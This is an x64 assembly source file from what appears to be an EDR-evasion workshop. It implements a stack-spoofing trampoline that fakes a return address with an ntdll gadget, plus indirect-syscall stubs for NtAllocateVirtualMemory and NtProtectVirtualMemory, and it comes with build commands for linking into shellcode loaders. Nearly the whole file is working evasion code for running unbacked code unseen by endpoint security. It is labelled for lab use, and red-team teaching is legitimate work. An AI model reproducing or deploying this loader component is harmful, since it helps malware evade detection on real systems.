; ===========================================================================
; asm/spoof.asm — stack-spoofing trampoline + x64 indirect-syscall stubs
; EDR Evasion Techniques Workshop — Part 3 (Loader: Stack Spoofing)
; Educational / authorized lab use only.
;
; Assemble (x64 Native Tools Command Prompt for VS 2022):
;     ml64 /c asm\spoof.asm          -> spoof.obj
; Link spoof.obj into the 3.x loaders, e.g.:
;     cl /EHsc /W4 3_1_stack_spoofing.cpp spoof.obj /Fe:3_1_stack_spoofing.exe
;
; MECHANISM (PDF 3.1.2):
;   A normal "call" pushes the caller's address — an address inside our
;   unbacked buffer — onto the stack, and EDRs read exactly that return
;   address when they rebuild the call stack of a monitored API.
;   Patch() reaches the target API with a JMP instead (nothing is pushed),
;   and pre-loads the fake return address slot with a "call r12" gadget
;   (41 FF D4) borrowed from ntdll .text. r12 holds the Fixup label, so when
;   the target API "returns" into the gadget, the gadget calls Fixup, which
;   restores the non-volatile registers and the stack frame.
;
;   Result: while the target API runs, its stack shows the ntdll gadget as
;   the caller (on the workshop author's build the gadget sits in ntdll!qsort,
;   PDF 3.1.5) instead of stackSpoofing+0x* / Unbacked.
;
; FRAME LAYOUT inside Patch (entry RSP = E):
;     E-0x100 .. E      workspace: saved rsi/rdi/r12 at +8/+0x10/+0x18
;     E-0x300 .. E-0x100  call frame: [E-0x300] = fake return address (gadget)
;     Total sub = 0x300 — this is why argument slots below are 0x300+0x28 etc.
;     (matches the PDF's "mov rdx, [rsp + 0x300 + 0x28]" and Fixup's
;      "add rsp, 0x300").
; ===========================================================================

.code

; ---------------------------------------------------------------------------
; UINT_PTR Patch(PVOID pTarget, UINT_PTR uArgCount, PVOID pGadget, ...)
;
;   rcx = pTarget      function or syscall stub to invoke
;   rdx = uArgCount    number of REAL arguments (4..11 supported)
;   r8  = pGadget      ntdll "call r12" gadget = fake return address
;   r9  = argument 1
;   [rsp+0x28 + 8*i]   arguments 2..n (standard x64 stack-argument slots of
;                      this varargs call)
;
;   For the indirect-syscall stubs the caller appends the "syscall; ret"
;   gadget as ONE EXTRA last argument; each stub reads it from its own stack
;   slot (see the PROCs below).
;
;   Returns whatever the target returned in rax (BOOL / NTSTATUS) — Fixup
;   does not touch rax.
; ---------------------------------------------------------------------------
Patch PROC
    ; ---- workspace: save the non-volatile registers we clobber -------------
    sub     rsp, 100h
    mov     [rsp+8],   rsi
    mov     [rsp+10h], rdi
    mov     [rsp+18h], r12

    ; ---- build the spoofed call frame --------------------------------------
    sub     rsp, 200h
    mov     r10, rcx               ; r10 = target function
    lea     r12, Fixup             ; r12 = restore point; ntdll gadget does "call r12"
    mov     [rsp], r8              ; FAKE return address on top of the stack
    mov     [rsp+100h], rdx        ; park uArgCount (rdx is about to be reused)

    ; ---- shift the first four arguments into the register slots ------------
    cmp     rdx, 4
    mov     rcx, r9                ; arg1
    mov     rdx, [rsp+300h+28h]    ; arg2 (caller's 5th slot = E+0x28)
    mov     r8,  [rsp+300h+30h]    ; arg3
    mov     r9,  [rsp+300h+38h]    ; arg4
    jle     Do_Call                ; 4 args or fewer -> everything is in registers

    ; ---- copy remaining stack arguments (arg5..argN) -----------------------
    mov     r11, [rsp+100h]        ; uArgCount
    sub     r11, 4                 ; number of stack arguments to copy
    lea     rsi, [rsp+300h+40h]    ; source: caller's arg5 (E+0x40)
    lea     rdi, [rsp+28h]         ; destination: target's arg5 slot
CopyArgs:
    mov     rax, [rsi]
    mov     [rdi], rax
    add     rsi, 8
    add     rdi, 8
    dec     r11
    jnz     CopyArgs

Do_Call:
    jmp     r10                    ; execute the target; it "returns" into the gadget

    ; ---- reached via the ntdll "call r12" gadget after the target returns --
    ; (at this point rsp == E-0x300: the target's ret popped the gadget and
    ;  the gadget's call r12 pushed it back)
Fixup:
    mov     rsi, [rsp+200h+8h]     ; = E-0x0F8 : saved rsi
    mov     rdi, [rsp+200h+10h]    ; = E-0x0F0 : saved rdi
    mov     r12, [rsp+200h+18h]    ; = E-0x0E8 : saved r12
    add     rsp, 300h
    ret                            ; back to the caller of Patch, rax untouched
Patch ENDP

; ---------------------------------------------------------------------------
; Indirect-syscall stubs (PDF 3.2.2). Each stub is invoked AS the target of
; Patch(), so on entry:
;     r10 will be loaded from rcx (arg1) per the NT syscall convention,
;     rdx/r8/r9 = args 2..4, real args 5+ on the stack at [rsp+0x28 ...],
;     and the "syscall; ret" gadget sits in the LAST argument slot:
;         7-arg call (6 real + gadget): [rsp+0x38]
;         6-arg call (5 real + gadget): [rsp+0x30]
; The SSNs below are for current Windows 10/11 builds. The 3.x loaders print
; the SSNs read from YOUR ntdll (CheckStubSSNs in common.h) and warn when
; these constants need updating for your build.
; ---------------------------------------------------------------------------

; NtAllocateVirtualMemory: 6 real arguments + gadget as the 7th slot
NtAllocateVirtualMemoryStub PROC
    mov     r10, rcx               ; NT convention: r10 = first argument
    mov     eax, 18h               ; SSN(NtAllocateVirtualMemory) - Win10/11
    mov     r11, [rsp+38h]         ; 7th slot = syscall;ret gadget
    jmp     r11
NtAllocateVirtualMemoryStub ENDP

; NtProtectVirtualMemory: 5 real arguments + gadget as the 6th slot
NtProtectVirtualMemoryStub PROC
    mov     r10, rcx
    mov     eax, 50h               ; SSN(NtProtectVirtualMemory) - Win10/11
    mov     r11, [rsp+30h]         ; 6th slot = syscall;ret gadget
    jmp     r11
NtProtectVirtualMemoryStub ENDP

END
